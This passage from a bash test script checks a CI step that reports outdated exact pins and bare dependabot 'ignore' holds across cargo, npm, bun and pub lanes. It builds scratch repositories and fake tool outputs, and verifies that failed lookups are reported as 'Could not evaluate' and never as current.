    d="$WORK/p-searchrc"; seed "$d"
    if ! out="$(cd "$d" && gh_shell "$step" RUNNER_TEMP="$d.tmp" LANES="cargo:/" GITHUB_STEP_SUMMARY="$d.summary" \
            FAKE_CARGO_METADATA="$d.meta" FAKE_CARGO_SEARCH="$fx/search.txt" FAKE_CARGO_SEARCH_RC=1 2>&1)"; then
        echo "a failing cargo search killed the report step: $(tail -n1 <<<"$out")"; rc=1
    else
        pins="$d.tmp/deps-cadence/pins.md"
        { grep -qF 'Could not evaluate' "$pins" && grep -qF 'serde: no latest version' "$pins"; } \
            || { echo "a failing cargo search was not reported as 'could not evaluate'"; rc=1; }
        ! grep -q 'No exact pin is behind' "$pins" || { echo "a failing cargo search was read as current"; rc=1; }
    fi
    d="$WORK/p-metarc"; seed "$d"
    if ! out="$(cd "$d" && gh_shell "$step" RUNNER_TEMP="$d.tmp" LANES="cargo:/" GITHUB_STEP_SUMMARY="$d.summary" \
            FAKE_CARGO_METADATA="$d.meta" FAKE_CARGO_METADATA_RC=1 2>&1)"; then
        echo "a failing cargo metadata killed the report step: $(tail -n1 <<<"$out")"; rc=1
    elif ! grep -qF 'Cargo.toml (cargo metadata output not recognised)' "$d.tmp/deps-cadence/pins.md"; then
        echo "a failing cargo metadata was not reported as 'could not evaluate'"; rc=1
    fi
    # No pub or cargo lane: nothing is written at all.
    d="$WORK/p-none"; seed "$d"
    if ! out="$(cd "$d" && gh_shell "$step" RUNNER_TEMP="$d.tmp" LANES="bun:/web npm:/" GITHUB_STEP_SUMMARY="$d.summary" 2>&1)"; then
        echo "the pub and cargo report failed with no such lane: $(tail -n1 <<<"$out")"; rc=1
    elif [ "$(cat "$d.tmp/deps-cadence/pins.md")" != "OLD SECTION" ] || [ -e "$d.summary" ]; then
        echo "a bun- and npm-only repo's report changed"; rc=1
    fi
    # Lanes but no exact pins.
    d="$WORK/p-nopin"; seed "$d"
    printf 'name: app\ndependencies:\n  http: ^1.0.0\n' > "$d/app/pubspec.yaml"
    echo '{"packages":[]}' > "$d.meta"
    if ! out="$(cd "$d" && gh_shell "$step" RUNNER_TEMP="$d.tmp" LANES="pub:/app cargo:/" GITHUB_STEP_SUMMARY="$d.summary" \
            FAKE_CARGO_METADATA="$d.meta" 2>&1)"; then
        echo "the pub and cargo report failed on a repo with no exact pins: $(tail -n1 <<<"$out")"; rc=1
    elif ! grep -qxF 'No pub or cargo lane declares an exact pin.' "$d.tmp/deps-cadence/pins.md"; then
        echo "no exact pins did not read 'No pub or cargo lane declares an exact pin.'"; rc=1
    fi
    # Like the bun and npm report, it never waits on a change.
    cond="$(step_block "$impl" "$REPORT2_STEP" | sed -n 's/^        if: //p')"
    [ -z "$cond" ] || { echo "the pub and cargo report's condition is '$cond'; it must run whether or not anything moved"; rc=1; }
    return "$rc"
}

# holds_checks <impl> <holds-script> — 14: the bare ignore: holds section (#524).
# The step carries a `{{IGNORE_RULES_AWK}}` placeholder that render-cadence.sh
# fills from lib-ecosystems.sh; this gate fills it the same way (from the same
# variable), so it executes the parser the validator and the renderer run.
holds_checks() {
    local impl="$1" step="$2" rc=0 d out fx="$WORK/h14" awkprog
    rm -rf "$fx"; mkdir -p "$fx"
    awkprog="$( . "$ROOT/skills/setup-deps/scripts/lib-ecosystems.sh"; printf '%s' "$IGNORE_RULES_AWK" )"
    [ -n "$awkprog" ] || { echo "lib-ecosystems.sh defines no IGNORE_RULES_AWK"; return 1; }
    grep -qxF '{{IGNORE_RULES_AWK}}' "$step" || { echo "the holds step has no {{IGNORE_RULES_AWK}} placeholder line (a hand copy of the parser?)"; return 1; }
    AWKPROG="$awkprog" perl -pe 'BEGIN { $p = $ENV{AWKPROG}; $p =~ s/\A\n//; } s/\A\{\{IGNORE_RULES_AWK\}\}\n\z/$p/' "$step" > "$fx/step.sh"
    ! grep -qF '{{IGNORE_RULES_AWK}}' "$fx/step.sh" || { echo "the placeholder was not filled"; return 1; }
    step="$fx/step.sh"

    cat > "$fx/dependabot.yml" <<'EOF'
version: 2
updates:
  - package-ecosystem: bun
    directory: /web
    ignore:
      # held: breaks the build
      - dependency-name: is-number
      - dependency-name: kind-of
        update-types: ["version-update:semver-major"]
      - dependency-name: left-pad
        versions: ["2.x"]
  - package-ecosystem: cargo
    directory: /
    ignore:
      - dependency-name: serde
  - package-ecosystem: gradle
    directory: /
    ignore:
      - dependency-name: com.example:lib
EOF
    echo '{"packages":[{"name":"serde","version":"1.0.100"},{"name":"anyhow","version":"1.0.0"}]}' > "$fx/meta.json"
    printf 'serde_json = "1.0.1"    # sibling first\nserde = "1.0.228"    # asked for\n' > "$fx/search.txt"
    printf 'serde = "1.0.100"    # current\n' > "$fx/search-current.txt"
    : > "$fx/empty.txt"
    # seed <name> <yml> — a scratch repo with the yml committed at .github/.
    seed() {
        d="$WORK/h14-$1"; rm -rf "$d" "$d.tmp" "$d.summary"; new_repo "$d"; mkdir -p "$d.tmp/deps-cadence"
        echo "OLD SECTION" > "$d.tmp/deps-cadence/pins.md"
        [ -z "${2:-}" ] || cp "$2" "$d/.github/dependabot.yml"
    }

    # Behind latest, in two refreshed ecosystems, and one that has no lookup.
    seed mixed "$fx/dependabot.yml"
    if ! out="$(cd "$d" && gh_shell "$step" RUNNER_TEMP="$d.tmp" LANES="bun:/web cargo:/" GITHUB_STEP_SUMMARY="$d.summary" \
            FAKE_BUN_OUTDATED="$FIX/bun-outdated-workspaces.txt" FAKE_CARGO_METADATA="$fx/meta.json" FAKE_CARGO_SEARCH="$fx/search.txt" 2>&1)"; then
        echo "the holds report failed: $(tail -n1 <<<"$out")"; rc=1
    else
        pins="$d.tmp/deps-cadence/pins.md"
        grep -qx 'OLD SECTION' "$pins" || { echo "the holds report did not append: earlier sections are gone"; rc=1; }
        grep -qxF '### Bare ignore: holds' "$pins" || { echo "no '### Bare ignore: holds' heading in pins.md"; rc=1; }
        grep -qxF '| Lane | Package | Resolved | Latest |' "$pins" || { echo "no holds table header"; rc=1; }
        grep -qF '| `bun:/web` | `is-number` | 6.0.0 | 7.0.0 |' "$pins" || { echo "a bare bun hold behind latest is not listed"; rc=1; }
        grep -qF '| `cargo:/` | `serde` | 1.0.100 | 1.0.228 |' "$pins" \
            || { echo "a bare cargo hold behind latest is missing or compared with a sibling crate: $(grep -F serde "$pins")"; rc=1; }
        if grep -qE '`(kind-of|left-pad)`' "$pins"; then
            echo "a hold limited by update-types or versions was listed as bare: $(grep -E 'kind-of|left-pad' "$pins" | head -1)"; rc=1
        fi
        grep -qF 'Could not evaluate (no lookup for gradle)' "$pins" || { echo "a gradle hold was not listed as 'Could not evaluate (no lookup for gradle)'"; rc=1; }
        grep -qF 'is-number' "$d.summary" || { echo "the holds report did not reach the job summary"; rc=1; }
        ! grep -qx 'OLD SECTION' "$d.summary" || { echo "the job summary repeated an earlier section"; rc=1; }
    fi
    # A hold added by hand since the last render is read from the file at run time.
    seed hand "$fx/dependabot.yml"
    printf '      - dependency-name: left-pad\n' >> "$d/.github/dependabot.yml"
    sed -i.bak '/versions: \["2.x"\]/d' "$d/.github/dependabot.yml" && rm -f "$d/.github/dependabot.yml.bak"
    if out="$(cd "$d" && gh_shell "$step" RUNNER_TEMP="$d.tmp" LANES="bun:/web cargo:/" GITHUB_STEP_SUMMARY="$d.summary" \
            FAKE_BUN_OUTDATED="$FIX/bun-outdated-workspaces.txt" FAKE_CARGO_METADATA="$fx/meta.json" FAKE_CARGO_SEARCH="$fx/search.txt" 2>&1)"; then
        grep -qF '`left-pad`' "$d.tmp/deps-cadence/pins.md" || { echo "a hold added by hand was not read from .github/dependabot.yml at run time"; rc=1; }
    else
        echo "the holds report failed on a hand-edited file: $(tail -n1 <<<"$out")"; rc=1
    fi
    # Everything current: the sentence, counted.
    cat > "$fx/current.yml" <<'EOF'
version: 2
updates:
  - package-ecosystem: cargo
    directory: /
    ignore:
      - dependency-name: serde
EOF
    seed current "$fx/current.yml"
    if ! out="$(cd "$d" && gh_shell "$step" RUNNER_TEMP="$d.tmp" LANES="cargo:/" GITHUB_STEP_SUMMARY="$d.summary" \
            FAKE_CARGO_METADATA="$fx/meta.json" FAKE_CARGO_SEARCH="$fx/search-current.txt" 2>&1)"; then
        echo "the holds report failed on a current repo: $(tail -n1 <<<"$out")"; rc=1
    elif ! grep -qF 'No bare ignore: hold is behind its latest release among the 1 evaluated.' "$d.tmp/deps-cadence/pins.md"; then
        echo "all-current did not read 'No bare ignore: hold is behind ... among the 1 evaluated.'"; rc=1
    fi
    # A failed lookup is "could not evaluate", never current.
    seed fail "$fx/dependabot.yml"
    if ! out="$(cd "$d" && gh_shell "$step" RUNNER_TEMP="$d.tmp" LANES="bun:/web cargo:/" GITHUB_STEP_SUMMARY="$d.summary" \
            FAKE_BUN_OUTDATED="$FIX/bun-outdated-no-lockfile.txt" FAKE_BUN_OUTDATED_RC=1 \
            FAKE_CARGO_METADATA="$fx/meta.json" FAKE_CARGO_SEARCH="$fx/empty.txt" FAKE_CARGO_SEARCH_RC=1 2>&1)"; then
        echo "failing lookups killed the holds step: $(tail -n1 <<<"$out")"; rc=1
    else
        pins="$d.tmp/deps-cadence/pins.md"
        grep -qF '`is-number`: Could not evaluate (bun outdated failed' "$pins" || { echo "a failing bun outdated was not 'Could not evaluate'"; rc=1; }
        grep -qF '`serde`: Could not evaluate (no latest version from cargo search)' "$pins" || { echo "a failing cargo search was not 'Could not evaluate'"; rc=1; }
        ! grep -q 'No bare ignore: hold is behind' "$pins" || { echo "a failed lookup was read as current"; rc=1; }
    fi
    # A failing cargo metadata is "could not evaluate" too, never current.
    seed cargofail "$fx/current.yml"
    if ! out="$(cd "$d" && gh_shell "$step" RUNNER_TEMP="$d.tmp" LANES="cargo:/" GITHUB_STEP_SUMMARY="$d.summary" \
            FAKE_CARGO_METADATA="$fx/empty.txt" FAKE_CARGO_METADATA_RC=1 FAKE_CARGO_SEARCH="$fx/search-current.txt" 2>&1)"; then
        echo "a failing cargo metadata killed the holds step: $(tail -n1 <<<"$out")"; rc=1
    else
        grep -qF '`serde`: Could not evaluate (cargo metadata output not recognised)' "$d.tmp/deps-cadence/pins.md" \
            || { echo "a failing cargo metadata was not 'Could not evaluate'"; rc=1; }
        ! grep -q 'No bare ignore: hold is behind' "$d.tmp/deps-cadence/pins.md" || { echo "a failed cargo metadata was read as current"; rc=1; }
    fi
    # A hold where no refreshed lane sits is not looked up as if one did.
    seed nolane "$fx/dependabot.yml"
    if out="$(cd "$d" && gh_shell "$step" RUNNER_TEMP="$d.tmp" LANES="cargo:/" GITHUB_STEP_SUMMARY="$d.summary" \
            FAKE_CARGO_METADATA="$fx/meta.json" FAKE_CARGO_SEARCH="$fx/search.txt" 2>&1)"; then
        grep -qF '`is-number`: Could not evaluate (no bun lane at /web is refreshed here)' "$d.tmp/deps-cadence/pins.md" \
            || { echo "a hold with no refreshed lane was not 'Could not evaluate'"; rc=1; }
    else
        echo "the holds report failed with no matching lane: $(tail -n1 <<<"$out")"; rc=1
    fi
    # No dependabot.yml, and a file with no bare hold.
    seed none
    rm -f "$d/.github/dependabot.yml"
    if ! out="$(cd "$d" && gh_shell "$step" RUNNER_TEMP="$d.tmp" LANES="bun:/web" GITHUB_STEP_SUMMARY="$d.summary" 2>&1)"; then
        echo "the holds report failed with no dependabot.yml: $(tail -n1 <<<"$out")"; rc=1
    elif ! grep -qxF 'No bare ignore: hold in .github/dependabot.yml.' "$d.tmp/deps-cadence/pins.md"; then
        echo "no dependabot.yml did not read 'No bare ignore: hold in .github/dependabot.yml.'"; rc=1
    fi
    # --- npm and pub, executed (the bun and cargo lanes above) -------------------
    # seed_npm <name> <yml> — apps/web and apps/api each declare react; the
    # root is a workspace root declaring only typescript.
    seed_npm() {
        seed "$1" "$2"
        mkdir -p "$d/apps/web" "$d/apps/api"
        echo '{"name":"root","workspaces":["apps/*"],"devDependencies":{"typescript":"^5.0.0"}}' > "$d/package.json"
        echo '{"name":"web","dependencies":{"react":"^18.0.0"}}' > "$d/apps/web/package.json"
        echo '{"name":"api","dependencies":{"react":"^18.0.0"}}' > "$d/apps/api/package.json"
        (cd "$d" && git add -A && git commit -qm npm)
    }
    mkdir -p "$fx/npm-behind" "$fx/npm-empty" "$fx/npm-null"
    echo '{"react":{"current":"18.0.0","wanted":"18.3.1","latest":"19.0.0"}}' > "$fx/npm-behind/apps_web_"
    echo '{"react":{"current":"18.2.0","wanted":"18.3.1","latest":"19.0.0"}}' > "$fx/npm-behind/apps_api_"
    echo '{}' > "$fx/npm-behind/root"
    echo '{}' > "$fx/npm-empty/apps_web_"; echo '{}' > "$fx/npm-empty/apps_api_"; echo '{}' > "$fx/npm-empty/root"
    echo '{"react":{"wanted":"18.3.1","latest":"19.0.0"}}' > "$fx/npm-null/apps_web_"
    echo '{"react":{"current":null,"wanted":"18.3.1","latest":"19.0.0"}}' > "$fx/npm-null/apps_api_"
    echo '{}' > "$fx/npm-null/root"
    printf 'not json at all\n' > "$fx/npm-garbage.txt"
    cat > "$fx/multi.yml" <<'EOF'
version: 2
updates:
  - package-ecosystem: npm
    directories: ["/apps/web", "/apps/api"]
    ignore:
      - dependency-name: react
EOF
    cat > "$fx/npm-one.yml" <<'EOF'
version: 2
updates:
  - package-ecosystem: npm
    directory: /apps/web
    ignore:
      - dependency-name: react
EOF
    cat > "$fx/npm-ghost.yml" <<'EOF'
version: 2
updates:
  - package-ecosystem: npm
    directory: /apps/web
    ignore:
      - dependency-name: reactt
      - dependency-name: typescript
EOF
    cat > "$fx/npm-root.yml" <<'EOF'
version: 2
updates:
  - package-ecosystem: npm
    directory: /
    ignore:
      - dependency-name: react
EOF
    # One entry with several directories: every directory is evaluated, not
    # just the first (the parser emits the rule once per directory, one rule id).
    seed_npm multidir "$fx/multi.yml"
    if ! out="$(cd "$d" && gh_shell "$step" RUNNER_TEMP="$d.tmp" LANES="npm:/apps/web npm:/apps/api" GITHUB_STEP_SUMMARY="$d.summary" \
            FAKE_NPM_DIR="$fx/npm-behind" FAKE_NPM_RC=1 2>&1)"; then
        echo "the holds report failed on a multi-directory npm entry: $(tail -n1 <<<"$out")"; rc=1
    else
        grep -qF '| `npm:/apps/web` | `react` | 18.0.0 | 19.0.0 |' "$d.tmp/deps-cadence/pins.md" \
            || { echo "a bare hold in the first directory of a directories: entry is missing (npm exit 1 with JSON must still be read)"; rc=1; }
        grep -qF '| `npm:/apps/api` | `react` | 18.2.0 | 19.0.0 |' "$d.tmp/deps-cadence/pins.md" \
            || { echo "a bare hold in the SECOND directory of a directories: entry was dropped"; rc=1; }
    fi
    # A package the lane does not contain is never read as current.
    seed_npm ghost "$fx/npm-ghost.yml"
    if ! out="$(cd "$d" && gh_shell "$step" RUNNER_TEMP="$d.tmp" LANES="npm:/apps/web" GITHUB_STEP_SUMMARY="$d.summary" \
            FAKE_NPM_DIR="$fx/npm-empty" 2>&1)"; then
        echo "the holds report failed on absent packages: $(tail -n1 <<<"$out")"; rc=1
    else
        pins="$d.tmp/deps-cadence/pins.md"
        grep -qF '`reactt`: Could not evaluate (not a dependency of this lane)' "$pins" || { echo "a typo'd hold was not 'Could not evaluate (not a dependency of this lane)'"; rc=1; }
        grep -qF '`typescript`: Could not evaluate (not a dependency of this lane)' "$pins" \
            || { echo "a dependency of ANOTHER manifest (the workspace root) was counted for apps/web"; rc=1; }
        ! grep -q 'No bare ignore: hold is behind' "$pins" || { echo "an absent package was read as current"; rc=1; }
    fi
    # A workspace member's dependency is looked up in the member, where it lives.
    seed_npm member "$fx/npm-root.yml"
    if ! out="$(cd "$d" && gh_shell "$step" RUNNER_TEMP="$d.tmp" LANES="npm:/" GITHUB_STEP_SUMMARY="$d.summary" \
            FAKE_NPM_DIR="$fx/npm-behind" FAKE_NPM_RC=1 2>&1)"; then
        echo "the holds report failed on a workspace member's dependency: $(tail -n1 <<<"$out")"; rc=1
    else
        grep -qF '| `npm:/` | `react` | 18.0.0 | 19.0.0 |' "$d.tmp/deps-cadence/pins.md" \
            || { echo "a hold on a workspace member's dependency was called current because the root run omitted it"; rc=1; }
    fi
    # An uninstalled package (no current) has no resolved version to compare.
    seed_npm null "$fx/npm-one.yml"
    if ! out="$(cd "$d" && gh_shell "$step" RUNNER_TEMP="$d.tmp" LANES="npm:/apps/web" GITHUB_STEP_SUMMARY="$d.summary" \
            FAKE_NPM_DIR="$fx/npm-null" FAKE_NPM_RC=1 2>&1)"; then
        echo "the holds report failed on an uninstalled npm package: $(tail -n1 <<<"$out")"; rc=1
    else
        pins="$d.tmp/deps-cadence/pins.md"
        grep -qF '`react`: Could not evaluate (npm reports no installed version of react in apps/web)' "$pins" \
            || { echo "an npm entry with no current version was not 'Could not evaluate': $(grep -F react "$pins")"; rc=1; }
        ! grep -qF 'unknown' "$pins" || { echo "an uninstalled npm package was listed with resolved 'unknown'"; rc=1; }
    fi
    # Unparseable npm output is "could not evaluate", never current.
    seed_npm garbage "$fx/npm-one.yml"
    if ! out="$(cd "$d" && gh_shell "$step" RUNNER_TEMP="$d.tmp" LANES="npm:/apps/web" GITHUB_STEP_SUMMARY="$d.summary" \
            FAKE_NPM_OUTDATED="$fx/npm-garbage.txt" 2>&1)"; then
        echo "unparseable npm output killed the holds step: $(tail -n1 <<<"$out")"; rc=1
    else
        grep -qF '`react`: Could not evaluate (npm outdated output not recognised)' "$d.tmp/deps-cadence/pins.md" \
            || { echo "unparseable npm output was not 'Could not evaluate'"; rc=1; }
    fi
    # pub: a direct dependency behind latest is listed; a package the pubspec lacks, and an unparseable answer, are not current.
    cat > "$fx/pub.yml" <<'EOF'
version: 2
updates:
  - package-ecosystem: pub
    directory: /app
    ignore:
      - dependency-name: http
      - dependency-name: ghostpkg
EOF
    echo '{"packages":[{"package":"http","current":{"version":"1.0.0"},"latest":{"version":"1.2.0"}}]}' > "$fx/pub-behind.json"
    seed pub "$fx/pub.yml"
    mkdir -p "$d/app"
    printf 'name: app\ndependencies:\n  http: ^1.0.0\n' > "$d/app/pubspec.yaml"
    (cd "$d" && git add -A && git commit -qm pub)
    if ! out="$(cd "$d" && gh_shell "$step" RUNNER_TEMP="$d.tmp" LANES="pub:/app" GITHUB_STEP_SUMMARY="$d.summary" \
            FAKE_FLUTTER_OUTDATED="$fx/pub-behind.json" 2>&1)"; then
        echo "the holds report failed on a pub lane: $(tail -n1 <<<"$out")"; rc=1
    else
        pins="$d.tmp/deps-cadence/pins.md"
        grep -qF '| `pub:/app` | `http` | 1.0.0 | 1.2.0 |' "$pins" || { echo "a bare pub hold behind latest is not listed"; rc=1; }
        grep -qF '`ghostpkg`: Could not evaluate (not a dependency of this lane)' "$pins" || { echo "a pub hold absent from the pubspec was not 'Could not evaluate'"; rc=1; }
    fi
    seed pubbad "$fx/pub.yml"
    mkdir -p "$d/app"
    printf 'name: app\ndependencies:\n  http: ^1.0.0\n' > "$d/app/pubspec.yaml"
    (cd "$d" && git add -A && git commit -qm pub)
    if ! out="$(cd "$d" && gh_shell "$step" RUNNER_TEMP="$d.tmp" LANES="pub:/app" GITHUB_STEP_SUMMARY="$d.summary" \
            FAKE_FLUTTER_OUTDATED="$fx/npm-garbage.txt" 2>&1)"; then
        echo "unparseable pub output killed the holds step: $(tail -n1 <<<"$out")"; rc=1
    else
        grep -qF '`http`: Could not evaluate (flutter pub outdated output not recognised)' "$d.tmp/deps-cadence/pins.md" \
            || { echo "unparseable pub output was not 'Could not evaluate'"; rc=1; }
    fi
    # npm's own failure (registry, auth) is a JSON {"error":…} envelope that parses
    # to no rows: it is a failed lookup, never "every hold is current".
    mkdir -p "$fx/npm-err"
    echo '{"error":{"code":"ECONNREFUSED","summary":"request to https://registry.npmjs.org/react failed"}}' > "$fx/npm-err/apps_web_"
    seed_npm npmerr "$fx/npm-one.yml"
    if ! out="$(cd "$d" && gh_shell "$step" RUNNER_TEMP="$d.tmp" LANES="npm:/apps/web" GITHUB_STEP_SUMMARY="$d.summary" \
            FAKE_NPM_DIR="$fx/npm-err" FAKE_NPM_RC=1 2>&1)"; then
        echo "an npm error envelope killed the holds step: $(tail -n1 <<<"$out")"; rc=1
    else
        pins="$d.tmp/deps-cadence/pins.md"
        grep -qF '`react`: Could not evaluate (npm outdated failed: request to https://registry.npmjs.org/react failed)' "$pins" \
            || { echo "an npm error envelope was not 'Could not evaluate (npm outdated failed: …)': $(grep -F react "$pins")"; rc=1; }
        ! grep -q 'No bare ignore: hold is behind' "$pins" || { echo "an npm error envelope was read as every hold current"; rc=1; }
    fi
    # One declaring directory answers, the other fails: the hold is not counted.
    mkdir -p "$fx/npm-half"
    echo '{}' > "$fx/npm-half/apps_web_"; echo 'not json' > "$fx/npm-half/apps_api_"; echo '{}' > "$fx/npm-half/root"
    seed_npm half "$fx/npm-root.yml"
    if ! out="$(cd "$d" && gh_shell "$step" RUNNER_TEMP="$d.tmp" LANES="npm:/" GITHUB_STEP_SUMMARY="$d.summary" \
            FAKE_NPM_DIR="$fx/npm-half" 2>&1)"; then
        echo "a half-failed npm lookup killed the holds step: $(tail -n1 <<<"$out")"; rc=1
    else
        pins="$d.tmp/deps-cadence/pins.md"
        grep -qF '`react`: Could not evaluate (npm outdated output not recognised)' "$pins" \
            || { echo "a hold whose second declaring directory failed was not 'Could not evaluate'"; rc=1; }
        ! grep -q 'No bare ignore: hold is behind' "$pins" || { echo "a hold with one failed declaring directory was read as current"; rc=1; }
    fi
    # A manifest that belongs to a deeper refreshed lane is not the parent lane's.
    cat > "$fx/npm-nested.yml" <<'EOF'
version: 2
updates:
  - package-ecosystem: npm
    directory: /
    ignore:
      - dependency-name: lodash
EOF
    seed_npm nested "$fx/npm-nested.yml"
    echo '{"name":"web","dependencies":{"react":"^18.0.0","lodash":"^4.0.0"}}' > "$d/apps/web/package.json"
    (cd "$d" && git add -A && git commit -qm nested)
    if ! out="$(cd "$d" && gh_shell "$step" RUNNER_TEMP="$d.tmp" LANES="npm:/ npm:/apps/web" GITHUB_STEP_SUMMARY="$d.summary" \
            FAKE_NPM_DIR="$fx/npm-empty" 2>&1)"; then
        echo "the holds report failed on nested lanes: $(tail -n1 <<<"$out")"; rc=1
    else
        grep -qF '`lodash`: Could not evaluate (not a dependency of this lane)' "$d.tmp/deps-cadence/pins.md" \
            || { echo "a dependency only a deeper lane's manifest declares was evaluated for the parent lane"; rc=1; }
    fi
    # bun prints peer and optional dependencies as "name (peer)" / "name (optional)".
    cat > "$fx/bun-peer.txt" <<'EOF'
bun outdated v1.4.2 (43848b5a7)
|------------------------------------------------------|
| Package              | Current | Update | Latest |
|----------------------|---------|--------|--------|
| is-even (peer)       | 0.1.0   | 0.1.0  | 1.0.0  |
|----------------------|---------|--------|--------|
| is-odd (optional)    | 2.0.0   | 2.0.0  | 3.0.0  |
|------------------------------------------------------|
EOF
    cat > "$fx/bun-peer.yml" <<'EOF'
version: 2
updates:
  - package-ecosystem: bun
    directory: /web
    ignore:
      - dependency-name: is-even
      - dependency-name: is-odd
EOF
    seed bunpeer "$fx/bun-peer.yml"
    echo '{"name":"web","peerDependencies":{"is-even":"^0.1.0"},"optionalDependencies":{"is-odd":"^2.0.0"}}' > "$d/web/package.json"
    (cd "$d" && git add -A && git commit -qm peer)
    if ! out="$(cd "$d" && gh_shell "$step" RUNNER_TEMP="$d.tmp" LANES="bun:/web" GITHUB_STEP_SUMMARY="$d.summary" \
            FAKE_BUN_OUTDATED="$fx/bun-peer.txt" 2>&1)"; then
        echo "the holds report failed on bun peer/optional rows: $(tail -n1 <<<"$out")"; rc=1
    else
        pins="$d.tmp/deps-cadence/pins.md"
        grep -qF '| `bun:/web` | `is-even` | 0.1.0 | 1.0.0 |' "$pins" || { echo "a behind bun peer dependency hold was not listed (the '(peer)' suffix?)"; rc=1; }
        grep -qF '| `bun:/web` | `is-odd` | 2.0.0 | 3.0.0 |' "$pins" || { echo "a behind bun optional dependency hold was not listed (the '(optional)' suffix?)"; rc=1; }
    fi
    # A pub dependency with no resolved version (path, git, sdk, unresolved) is not current.
    echo '{"packages":[{"package":"http","current":null,"latest":{"version":"1.2.0"}}]}' > "$fx/pub-null.json"
    seed pubnull "$fx/pub.yml"
    mkdir -p "$d/app"
    printf 'name: app\ndependencies:\n  http: ^1.0.0\n' > "$d/app/pubspec.yaml"
    (cd "$d" && git add -A && git commit -qm pub)
    if ! out="$(cd "$d" && gh_shell "$step" RUNNER_TEMP="$d.tmp" LANES="pub:/app" GITHUB_STEP_SUMMARY="$d.summary" \
            FAKE_FLUTTER_OUTDATED="$fx/pub-null.json" 2>&1)"; then
        echo "the holds report failed on a pub entry with no current version: $(tail -n1 <<<"$out")"; rc=1
    else
        grep -qF '`http`: Could not evaluate (pub reports no installed version of http in app)' "$d.tmp/deps-cadence/pins.md" \
            || { echo "a pub entry with no current version was not 'Could not evaluate': $(grep -F http "$d.tmp/deps-cadence/pins.md")"; rc=1; }
    fi
    # Empty npm output is not "nothing outdated": npm prints {} itself for that.
    seed_npm npmnone "$fx/npm-one.yml"
    if ! out="$(cd "$d" && gh_shell "$step" RUNNER_TEMP="$d.tmp" LANES="npm:/apps/web" GITHUB_STEP_SUMMARY="$d.summary" \
            FAKE_NPM_OUTDATED="$fx/empty.txt" 2>&1)"; then
        echo "empty npm output killed the holds step: $(tail -n1 <<<"$out")"; rc=1
    else
        grep -qF '`react`: Could not evaluate (npm outdated produced no output)' "$d.tmp/deps-cadence/pins.md" \
            || { echo "empty npm output was not 'Could not evaluate (npm outdated produced no output)': $(grep -F react "$d.tmp/deps-cadence/pins.md")"; rc=1; }
        ! grep -q 'No bare ignore: hold is behind' "$d.tmp/deps-cadence/pins.md" || { echo "empty npm output was read as current"; rc=1; }
    fi
    # A name pattern is not a package: no lookup, "Could not evaluate".
    cat > "$fx/pattern.yml" <<'EOF'
version: 2
updates:
  - package-ecosystem: bun
    directory: /web
    ignore:
      - dependency-name: "@types/*"
EOF
    seed pattern "$fx/pattern.yml"
    if ! out="$(cd "$d" && gh_shell "$step" RUNNER_TEMP="$d.tmp" LANES="bun:/web" GITHUB_STEP_SUMMARY="$d.summary" 2>&1)"; then
        echo "a name-pattern hold killed the holds step: $(tail -n1 <<<"$out")"; rc=1
    else
        grep -qF '`@types/*`: Could not evaluate (a name pattern, not a package)' "$d.tmp/deps-cadence/pins.md" \
            || { echo "a name-pattern hold was not 'Could not evaluate (a name pattern, not a package)': $(tail -n3 "$d.tmp/deps-cadence/pins.md")"; rc=1; }
        ! grep -q 'No bare ignore: hold is behind' "$d.tmp/deps-cadence/pins.md" || { echo "a name-pattern hold was read as current"; rc=1; }
    fi
    # A crate Cargo.lock does not hold is not current.
    cat > "$fx/ghost-crate.yml" <<'EOF'
version: 2
updates:
  - package-ecosystem: cargo
    directory: /
    ignore:
      - dependency-name: ghostcrate
EOF
    seed ghostcrate "$fx/ghost-crate.yml"
    if ! out="$(cd "$d" && gh_shell "$step" RUNNER_TEMP="$d.tmp" LANES="cargo:/" GITHUB_STEP_SUMMARY="$d.summary" \
            FAKE_CARGO_METADATA="$fx/meta.json" FAKE_CARGO_SEARCH="$fx/search.txt" 2>&1)"; then
        echo "a crate missing from Cargo.lock killed the holds step: $(tail -n1 <<<"$out")"; rc=1
    else
        grep -qF '`ghostcrate`: Could not evaluate (not in Cargo.lock)' "$d.tmp/deps-cadence/pins.md" \
            || { echo "a crate missing from Cargo.lock was not 'Could not evaluate (not in Cargo.lock)'"; rc=1; }
        ! grep -q 'No bare ignore: hold is behind' "$d.tmp/deps-cadence/pins.md" || { echo "a crate missing from Cargo.lock was read as current"; rc=1; }
    fi
    # Two versions of one crate: the held DIRECT dependency decides; an ambiguous name is not compared.
    cat > "$fx/dup-meta.json" <<'EOF'
{"packages":[
  {"id":"app 0.1.0","name":"app","version":"0.1.0"},
  {"id":"serde 1.0.100","name":"serde","version":"1.0.100"},
  {"id":"serde 0.9.0","name":"serde","version":"0.9.0"},
  {"id":"dep 1.0.0","name":"dep","version":"1.0.0"}],
 "workspace_members":["app 0.1.0"],
 "resolve":{"nodes":[
  {"id":"app 0.1.0","deps":[{"name":"serde","pkg":"serde 1.0.100"},{"name":"dep","pkg":"dep 1.0.0"}]},
  {"id":"dep 1.0.0","deps":[{"name":"serde","pkg":"serde 0.9.0"}]},
  {"id":"serde 1.0.100","deps":[]},{"id":"serde 0.9.0","deps":[]}]}}
EOF
    # The transitive copy is listed FIRST, so a first-match lookup compares the wrong one.
    jq '.packages |= (map(select(.name=="serde")) | sort_by(.version)) + map(select(.name!="serde"))' "$fx/dup-meta.json" > "$fx/dup-meta-rev.json"
    jq '.resolve.nodes[0].deps += [{"name":"serde","pkg":"serde 0.9.0"}]' "$fx/dup-meta-rev.json" > "$fx/dup-meta-ambiguous.json"
    jq '.resolve.nodes[0].deps |= map(select(.name != "serde"))' "$fx/dup-meta-rev.json" > "$fx/dup-meta-transitive.json"
    seed dupcrate "$fx/current.yml"
    if ! out="$(cd "$d" && gh_shell "$step" RUNNER_TEMP="$d.tmp" LANES="cargo:/" GITHUB_STEP_SUMMARY="$d.summary" \
            FAKE_CARGO_METADATA="$fx/dup-meta-rev.json" FAKE_CARGO_SEARCH="$fx/search-current.txt" 2>&1)"; then
        echo "a duplicate crate killed the holds step: $(tail -n1 <<<"$out")"; rc=1
    elif ! grep -qF 'No bare ignore: hold is behind its latest release among the 1 evaluated.' "$d.tmp/deps-cadence/pins.md"; then
        echo "a duplicate crate was compared with the wrong copy, not the workspace member's 1.0.100: $(tail -n3 "$d.tmp/deps-cadence/pins.md")"; rc=1
    fi
    for v in ambiguous transitive; do
        seed "dup$v" "$fx/current.yml"
        if ! out="$(cd "$d" && gh_shell "$step" RUNNER_TEMP="$d.tmp" LANES="cargo:/" GITHUB_STEP_SUMMARY="$d.summary" \
